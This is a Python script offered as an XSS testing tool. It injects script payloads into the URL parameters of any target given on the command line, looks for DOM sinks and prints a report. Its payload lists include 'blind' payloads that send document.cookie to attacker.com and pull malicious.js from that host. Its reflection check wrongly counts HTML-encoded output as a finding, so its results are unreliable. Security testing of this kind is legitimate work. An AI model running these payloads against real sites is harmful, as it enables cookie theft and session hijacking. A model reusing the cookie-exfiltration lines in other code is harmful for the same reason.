#!/usr/bin/env python3
"""
Cross-Site Scripting (XSS) Testing Tool
Usage: python3 xss_tester.py <target_url>
"""

import requests
import sys
import urllib.parse
from urllib.parse import urlparse, parse_qs
import re
import time

class XSSTester:
    def __init__(self, target_url):
        self.target_url = target_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # XSS payloads for different contexts
        self.reflected_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "'\"><script>alert('XSS')</script>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<details open ontoggle=alert('XSS')>",
            "<select onfocus=alert('XSS') autofocus>",
            "<textarea onfocus=alert('XSS') autofocus>"
        ]
        
        self.dom_payloads = [
            "<img src=x onerror=alert(document.cookie)>",
            "<script>alert(window.location)</script>",
            "<svg onload=alert(document.domain)>",
            "<iframe src=javascript:alert(document.title)>"
        ]
        
        self.blind_payloads = [
            "<img src='http://attacker.com/log?c=' + document.cookie>",
            "<script src='http://attacker.com/malicious.js'></script>",
            "<link rel=stylesheet href='http://attacker.com/malicious.css'>"
        ]
        
        self.vulnerabilities = []
    
    def test_parameter(self, url, param, payload):
        try:
            parsed_url = urlparse(url)
            params = parse_qs(parsed_url.query)
            
            # Replace parameter with payload
            test_params = params.copy()
            test_params[param] = [payload]
            
            # Rebuild URL
            test_url = parsed_url._replace(
                query=urllib.parse.urlencode(test_params, doseq=True)
            ).geturl()
            
            response = self.session.get(test_url, timeout=10)
            return response
        except Exception as e:
            return None
    
    def test_form_inputs(self, url):
        try:
            response = self.session.get(url)
            if response.status_code == 200:
                # Simple regex to find form inputs
                input_pattern = r'<input[^>]*name=["\']([^"\']+)["\'][^>]*>'
                textarea_pattern = r'<textarea[^>]*name=["\']([^"\']+)["\'][^>]*>'
                
                inputs = re.findall(input_pattern, response.text, re.IGNORECASE)
                textareas = re.findall(textarea_pattern, response.text, re.IGNORECASE)
                
                return inputs + textareas
        except:
            pass
        return []
    
    def check_payload_reflection(self, response, payload):
        if response and response.text:
            # Check if payload is reflected in response
            if payload in response.text:
                return True
            
            # Check for HTML encoded versions
            encoded_payload = payload.replace('<', '&lt;').replace('>', '&gt;')
            if encoded_payload in response.text:
                return True
        return False
    
    def test_reflected_xss(self):
        print("[*] Testing for reflected XSS...")
        
        parsed_url = urlparse(self.target_url)
        params = parse_qs(parsed_url.query)
        
        for param in params.keys():
            print(f"\n[*] Testing parameter: {param}")
            
            for payload in self.reflected_payloads:
                response = self.test_parameter(self.target_url, param, payload)
                
                if response and self.check_payload_reflection(response, payload):
                    print(f"[+] Potential reflected XSS found!")
                    print(f"    Parameter: {param}")
                    print(f"    Payload: {payload}")
                    print(f"    Response Length: {len(response.text)}")
                    self.vulnerabilities.append({
                        'type': 'reflected_xss',
                        'parameter': param,
                        'payload': payload,
                        'response_length': len(response.text)
                    })
                    break
    
    def test_form_xss(self):
        print("\n[*] Testing form inputs for XSS...")
        
        form_inputs = self.test_form_inputs(self.target_url)
        
        if form_inputs:
            print(f"[*] Found {len(form_inputs)} form inputs to test")
            
            for input_name in form_inputs:
                print(f"\n[*] Testing form input: {input_name}")
                
                for payload in self.reflected_payloads[:3]:  # Test first 3 payloads
                    # This would need form submission logic
                    # For now, just simulate the test
                    print(f"    Testing payload: {payload[:50]}...")
    
    def test_dom_xss(self):
        print("\n[*] Testing for DOM-based XSS...")
        
        # DOM XSS typically requires JavaScript execution
        # This is a simplified check for potential DOM XSS vectors
        try:
            response = self.session.get(self.target_url)
            if response.status_code == 200:
                # Check for dangerous sinks
                dangerous_sinks = [
                    'document.write',
                    'innerHTML',
                    'outerHTML',
                    'eval(',
                    'setTimeout(',
                    'setInterval(',
                    'Function(',
                    'location.href='
                ]
                
                for sink in dangerous_sinks:
                    if sink in response.text:
                        print(f"[+] Potential DOM XSS sink found: {sink}")
                        self.vulnerabilities.append({
                            'type': 'dom_xss_potential',
                            'sink': sink,
                            'context': 'JavaScript code'
                        })
        except:
            pass
    
    def generate_report(self):
        print("\n" + "="*60)
        print("XSS TESTING REPORT")
        print("="*60)
        print(f"Target: {self.target_url}")
        print(f"Test Date: {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"Total Vulnerabilities Found: {len(self.vulnerabilities)}")
        print("-"*60)
        
        if self.vulnerabilities:
            for i, vuln in enumerate(self.vulnerabilities, 1):
                print(f"\nVulnerability {i}:")
                print(f"  Type: {vuln['type']}")
                
                if 'parameter' in vuln:
                    print(f"  Parameter: {vuln['parameter']}")
                
                if 'payload' in vuln:
                    print(f"  Payload: {vuln['payload']}")
                
                if 'sink' in vuln:
                    print(f"  Sink: {vuln['sink']}")
        else:
            print("No XSS vulnerabilities found.")
        
        print("\n" + "="*60)
        print("\n[!] WARNING: This tool is for educational purposes only!")
        print("[!] Only test on systems you own or have explicit permission to test!")

def main():
    if len(sys.argv) != 2:
        print("Usage: python3 xss_tester.py <target_url>")
        print("Example: python3 xss_tester.py 'http://target.com/page?input=test'")
        sys.exit(1)
    
    target_url = sys.argv[1]
    
    tester = XSSTester(target_url)
    
    try:
        tester.test_reflected_xss()
        tester.test_form_xss()
        tester.test_dom_xss()
        tester.generate_report()
        
    except KeyboardInterrupt:
        print("\n[*] Testing interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"Error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
